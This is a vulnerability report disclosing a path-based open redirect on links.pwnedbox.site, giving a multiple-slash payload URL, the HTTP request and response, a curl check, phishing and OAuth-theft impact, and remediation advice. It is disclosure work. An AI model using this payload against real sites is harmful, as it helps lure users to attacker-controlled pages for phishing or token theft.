## Title
Path-Based Open Redirect - `links.pwnedbox.site`

## Description
**Affected URL:** https://links.pwnedbox.site/

**Affected Parameter / Field:** URL Request Path (`GET /<PATH>`)  

**Vulnerability Type:** Unvalidated Redirects and Forwards (Open Redirect)

A **Path-Based Open Redirect** vulnerability exists in the request path handling of `https://links[.]pwnedbox.site/`. When processing incoming requests, the application reflects the raw request URI path directly into the `Location` HTTP response header without proper domain or path validation.

While standard single-slash paths (e.g., `/index.php`) redirect internally within the site, prepending multiple forward slashes (`////://bing.com`) causes the server to emit a protocol-relative external URL in the `Location` header (`//://bing.com...`), redirecting the victim's browser off-site to an attacker-controlled domain.

## Steps to Reproduce
1. Navigate directly to `https://links.pwnedbox.site////://bing.comindex.php?category=developers&page=1` in a web browser (or send the HTTP request below).
2. Observe that the server responds with an `HTTP 301/302` redirect containing `//://bing.comindex.php?category=developers&page=1` in the `Location` header, automatically forwarding the browser to `bing.com`.

## POC (Proof of Concept)
### Payload URL for https://links.pwnedbox.site/

```text
https://links[.]pwnedbox.site////://bing.comindex.php?category=developers&page=1
```

### HTTP Request
```http
GET ////://bing.comindex.php?category=developers&page=1 HTTP/2
Host: links[.]pwnedbox.site
User-Agent: Mozilla/5.0
Accept: text/html,application/xhtml+xml
```

### HTTP Response
```http
HTTP/2 302 Found
Content-Type: text/html; charset=UTF-8
Location: //://bing.comindex.php?category=developers&page=1
```

### cURL Verification
```bash
curl -i "https://links[.]pwnedbox.site////://bing.comindex.php?category=developers&page=1"
```

## Impact
An attacker can craft a malicious link using the trusted `https://links[.]pwnedbox.site/` domain and trick users into clicking it to redirect them seamlessly to an attacker-controlled website. Successful exploitation allows an attacker to:
* Conduct highly convincing **phishing and credential-harvesting attacks** by leveraging user trust in the legitimate `links[.]pwnedbox.site` domain.
* Distribute malware or redirect victims to malicious landing pages.
* Potentially chain the open redirect with **OAuth token theft** or **SSRF** bypasses if trusted third-party integrations rely on this domain.

## Remediation
* **Normalize & Validate Redirect Paths:** Normalize incoming request paths to collapse multiple leading slashes (`////` to `/`) and enforce that all internal redirects resolve strictly to relative paths on `links[.]pwnedbox.site` (rejecting any path starting with `//` or containing a host/scheme).
* **Use Strict Allowlist Validation:** Validate redirect destinations against an explicit server-side allowlist of approved internal routes before issuing a `Location` header.
